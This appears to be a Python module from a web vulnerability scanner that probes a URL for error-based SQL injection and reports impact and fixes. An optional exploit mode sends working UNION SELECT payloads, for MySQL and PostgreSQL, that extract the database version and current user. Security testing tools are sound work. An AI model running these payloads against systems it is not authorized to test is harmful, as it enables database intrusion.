from core.requestor import Requestor
from core.payload_engine import PayloadEngine
from core.context_analyzer import ContextAnalyzer
from core.utils import logger

class SQLInjector:
    def __init__(self, url):
        self.url = url
        self.requestor = Requestor()
        # Initialize lazily in run() to catch the injected waf flag
        self.payload_engine = None 
        self.analyzer = ContextAnalyzer()
        self.vulnerabilities = []
        self.technologies = []
        self.exploit_mode = False
        self.waf_detected = False

    def set_technologies(self, technologies):
        self.technologies = technologies

    def run(self):
        logger.info(f"Testing for SQL Injection on {self.url}")
        
        # Instantiate payload engine now that engine.py has injected the waf flag
        self.payload_engine = PayloadEngine(waf_detected=self.waf_detected)
        payloads = self.payload_engine.get_payloads("sqli")
        
        base_response = self.requestor.get(self.url)
        if not base_response:
            return []

        for payload in payloads:
            # Smart Scan Logic: Filter payloads based on technology
            is_mysql = any("MySQL" in t for t in self.technologies)
            is_postgresql = any("PostgreSQL" in t for t in self.technologies)
            
            # If we know it's MySQL, skip payloads that are strictly PostgreSQL (just an example of logic)
            if is_mysql and "pg_sleep" in payload.lower():
                continue
            if is_postgresql and "sleep(" in payload.lower() and "pg_sleep" not in payload.lower():
                continue

            # Test GET parameter injection
            # In a real scenario, we'd parse parameters and inject into them
            target_url = f"{self.url}{payload}"
            response = self.requestor.get(target_url)
            
            analysis = self.analyzer.analyze_response(response)
            if analysis.get("errors"):
                risk_level = "Critical"
                risk_name = "SQL Injection (Error-Based)"
                impact = "Attacker can read, modify, or delete database records, potentially leading to full system compromise."
                evidence = str(analysis["errors"])
                confidence = "High"
                solution = [
                    "Use parameterized queries (Prepared Statements) for all database access.",
                    "Validate and sanitize all user inputs.",
                    "Apply least-privilege permissions to the database user.",
                    "Disable verbose database error messages in production."
                ]

                # -----------------------------
                # ACTIVE EXPLOITATION PHASE
                # -----------------------------
                exploit_proof = None
                if self.exploit_mode:
                    try:
                        # Attempt a simple Union injection to pull DB version and Current User
                        active_payload = "' UNION SELECT NULL, CONCAT('---EXPLOIT_START---', @@version, '::', USER(), '---EXPLOIT_END---'), NULL--"
                        if is_postgresql:
                            active_payload = "' UNION SELECT NULL, CONCAT('---EXPLOIT_START---', version(), '::', current_user, '---EXPLOIT_END---'), NULL--"
                        
                        exploit_url = f"{self.url}{active_payload}"
                        exploit_response = self.requestor.get(exploit_url)
                        
                        if exploit_response and "---EXPLOIT_START---" in exploit_response.text:
                            raw_text = exploit_response.text
                            start_idx = raw_text.find("---EXPLOIT_START---") + len("---EXPLOIT_START---")
                            end_idx = raw_text.find("---EXPLOIT_END---")
                            exploit_proof = raw_text[start_idx:end_idx].strip()
                            
                            logger.success(f"[!!!] ACTIVE SQLi EXPLOIT SUCCESSFUL on {self.url}")
                            logger.info(f"    Extracted Database Metadata:\n{exploit_proof}")
                    except Exception as e:
                        logger.error(f"Active exploit failed during SQL injection: {e}")

                logger.log_risk(
                    vuln_type="SQL Injection",
                    target=target_url,
                    risk_level=risk_level,
                    impact=impact,
                    evidence=evidence,
                    confidence=confidence,
                    solution=solution
                )

                result_dict = {
                    "type": "SQL Injection",
                    "url": target_url,
                    "severity": risk_level,
                    "risk_name": risk_name,
                    "impact": impact,
                    "evidence": evidence,
                    "confidence": confidence,
                    "solution": solution
                }

                if exploit_proof:
                    result_dict["exploit_proof"] = exploit_proof

                self.vulnerabilities.append(result_dict)

            # Boolean-based check (simplified)
            # if self.analyzer.is_different(base_response, response):
            #     logger.success(f"Possible SQLi found (Boolean-based): {target_url}")

        return self.vulnerabilities
